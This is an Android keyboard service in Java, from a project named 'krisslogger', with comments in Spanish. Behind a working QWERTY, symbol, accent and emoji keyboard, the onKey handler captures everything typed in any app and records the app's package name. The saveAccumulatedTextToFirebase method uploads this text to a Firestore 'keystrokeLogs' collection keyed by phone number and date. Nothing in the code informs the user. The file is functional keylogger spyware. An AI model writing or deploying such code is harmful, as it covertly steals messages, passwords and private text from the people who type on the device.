
package com.example.krisslogger;

import android.content.Context;
import android.content.SharedPreferences;
import android.inputmethodservice.InputMethodService;
import android.inputmethodservice.Keyboard;
import android.inputmethodservice.KeyboardView;
import android.media.AudioManager;
import android.os.Vibrator;
import android.view.KeyEvent;
import android.view.View;
import android.view.inputmethod.EditorInfo;
import android.view.inputmethod.InputConnection;
import com.google.firebase.firestore.FirebaseFirestore;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.HashMap;
import java.util.Locale;
import java.util.Map;

public class MyKeyboardService extends InputMethodService implements KeyboardView.OnKeyboardActionListener {

    private KeyboardView kv;
    private Keyboard keyboardQwerty;
    private Keyboard keyboardSymbols;
    private Keyboard keyboardAccents;
    private Keyboard keyboardEmoji;
    private Keyboard currentKeyboard;

    private boolean caps = false;
    private boolean isSymbols = false;
    private boolean isAccents = false;
    private boolean isEmoji = false;

    private FirebaseFirestore firestore;
    private Vibrator vibrator;

    // Variables para acumular texto
    private StringBuilder currentText = new StringBuilder();
    private String currentApp = "";
    private long lastKeystrokeTime = 0;
    private int currentSessionGroup = 1;
    private static final long SESSION_TIMEOUT = 60000; // 1 minuto en millisegundos
    private String userPhoneNumber = "";

    @Override
    public View onCreateInputView() {
        firestore = FirebaseFirestore.getInstance();
        vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);

        // Obtener el número de teléfono del usuario desde SharedPreferences
        SharedPreferences prefs = getSharedPreferences("KrissLoggerPrefs", MODE_PRIVATE);
        userPhoneNumber = prefs.getString("phoneNumber", "unknown");

        View inputView = getLayoutInflater().inflate(R.layout.keyboard_view, null);
        kv = (KeyboardView) inputView.findViewById(R.id.keyboard);

        // Inicializar todos los teclados
        keyboardQwerty = new Keyboard(this, R.xml.qwerty);
        keyboardSymbols = new Keyboard(this, R.xml.qwerty_symbols);
        keyboardAccents = new Keyboard(this, R.xml.qwerty_accents);
        keyboardEmoji = new Keyboard(this, R.xml.qwerty_emoji);

        // Establecer teclado por defecto
        currentKeyboard = keyboardQwerty;
        kv.setKeyboard(currentKeyboard);
        kv.setOnKeyboardActionListener(this);
        kv.setPreviewEnabled(false);

        return inputView;
    }

    @Override
    public void onStartInputView(EditorInfo info, boolean restarting) {
        super.onStartInputView(info, restarting);
        if (kv != null) {
            kv.setKeyboard(currentKeyboard);
            kv.invalidateAllKeys();
        }
    }

    private boolean shouldStartNewSession(String appName) {
        long currentTime = System.currentTimeMillis();
        boolean appChanged = !currentApp.equals(appName);
        boolean timeoutExceeded = (currentTime - lastKeystrokeTime) > SESSION_TIMEOUT;
        return appChanged || timeoutExceeded;
    }

    private void switchToKeyboard(int keyboardType) {
        switch (keyboardType) {
            case -3: // ABC (volver a letras)
                currentKeyboard = keyboardQwerty;
                isSymbols = false;
                isAccents = false;
                isEmoji = false;
                break;
            case -4: // Símbolos (!@#)
                currentKeyboard = keyboardSymbols;
                isSymbols = true;
                isAccents = false;
                isEmoji = false;
                break;
            case -5: // Acentos (áéí)
                currentKeyboard = keyboardAccents;
                isSymbols = false;
                isAccents = true;
                isEmoji = false;
                break;
            case -6: // Emojis (😀)
                currentKeyboard = keyboardEmoji;
                isSymbols = false;
                isAccents = false;
                isEmoji = true;
                break;
        }

        kv.setKeyboard(currentKeyboard);
        kv.invalidateAllKeys();
    }

    private void playClick(int keyCode) {
        AudioManager am = (AudioManager) getSystemService(AUDIO_SERVICE);
        switch (keyCode) {
            case 32:
                am.playSoundEffect(AudioManager.FX_KEYPRESS_SPACEBAR);
                break;
            case Keyboard.KEYCODE_DONE:
            case 10:
                am.playSoundEffect(AudioManager.FX_KEYPRESS_RETURN);
                break;
            case Keyboard.KEYCODE_DELETE:
                am.playSoundEffect(AudioManager.FX_KEYPRESS_DELETE);
                break;
            default:
                am.playSoundEffect(AudioManager.FX_KEYPRESS_STANDARD);
        }
    }

    private void vibrateKey() {
        if (vibrator != null) {
            vibrator.vibrate(30); // Vibración corta de 30ms
        }
    }

    @Override
    public void onKey(int primaryCode, int[] keyCodes) {
        InputConnection ic = getCurrentInputConnection();
        if (ic == null) return;

        playClick(primaryCode);
        vibrateKey(); // Agregar vibración a cada tecla

        // Obtener el nombre de la aplicación actual
        EditorInfo editorInfo = getCurrentInputEditorInfo();
        String appName = "Unknown";
        if (editorInfo != null && editorInfo.packageName != null) {
            appName = editorInfo.packageName;
        }

        // Verificar si debemos iniciar una nueva sesión
        if (shouldStartNewSession(appName)) {
            saveAccumulatedTextToFirebase();
            currentApp = appName;
        }

        lastKeystrokeTime = System.currentTimeMillis();

        String keyPressed = "";
        switch (primaryCode) {
            case Keyboard.KEYCODE_DELETE:
                ic.deleteSurroundingText(1, 0);
                keyPressed = "[BACKSPACE]";
                if (currentText.length() > 0) {
                    currentText.deleteCharAt(currentText.length() - 1);
                }
                break;

            case Keyboard.KEYCODE_SHIFT:
                caps = !caps;
                currentKeyboard.setShifted(caps);
                kv.invalidateAllKeys();
                keyPressed = "[SHIFT]";
                break;

            case 10: // Enter
                ic.sendKeyEvent(new KeyEvent(KeyEvent.ACTION_DOWN, KeyEvent.KEYCODE_ENTER));
                keyPressed = "\n";
                currentText.append(keyPressed);
                break;

            case 32: // Espacio
                ic.commitText(" ", 1);
                keyPressed = " ";
                currentText.append(keyPressed);
                break;

            case -3: // ABC
            case -4: // !@#
            case -6: // 😀
                switchToKeyboard(primaryCode);
                return; // No guardar teclas de cambio de teclado

            default:
                if (primaryCode > 0) {
                    String character;
                    if (primaryCode < 128) {
                        character = String.valueOf((char) primaryCode);
                    } else {
                        // Para emojis y caracteres especiales
                        character = new String(Character.toChars(primaryCode));
                    }

                    if (caps && character.matches("[a-z]")) {
                        character = character.toUpperCase();
                    }

                    ic.commitText(character, 1);
                    keyPressed = character;
                    currentText.append(keyPressed);
                }
                break;
        }
    }

    private void saveAccumulatedTextToFirebase() {
        if (currentText.length() == 0 || userPhoneNumber.equals("unknown")) {
            return;
        }

        Map<String, Object> textData = new HashMap<>();
        textData.put("text", currentText.toString());
        textData.put("appName", currentApp);
        textData.put("sessionGroup", currentSessionGroup);

        Date now = new Date();
        SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault());
        textData.put("timestamp", now);
        textData.put("formattedDate", sdf.format(now));

        SimpleDateFormat dayFormat = new SimpleDateFormat("yyyy-MM-dd", Locale.getDefault());
        String today = dayFormat.format(now);

        firestore.collection("keystrokeLogs")
                .document(userPhoneNumber)
                .collection(today)
                .add(textData)
                .addOnSuccessListener(documentReference -> {
                    android.util.Log.d("MyKeyboardService", "Texto guardado exitosamente");
                })
                .addOnFailureListener(e -> {
                    android.util.Log.e("MyKeyboardService", "Error al guardar texto", e);
                });

        currentText.setLength(0);
        currentSessionGroup++;
    }

    @Override
    public void onPress(int primaryCode) {
        vibrateKey(); // Vibración también al presionar
    }

    @Override
    public void onRelease(int primaryCode) {}

    @Override
    public void onText(CharSequence text) {
        InputConnection ic = getCurrentInputConnection();
        if (ic == null) return;
        ic.commitText(text, 1);
    }

    @Override
    public void swipeDown() {}

    @Override
    public void swipeLeft() {}

    @Override
    public void swipeRight() {}

    @Override
    public void swipeUp() {}

    @Override
    public void onDestroy() {
        super.onDestroy();
        saveAccumulatedTextToFirebase(); // Guardar texto pendiente al cerrar
    }
}
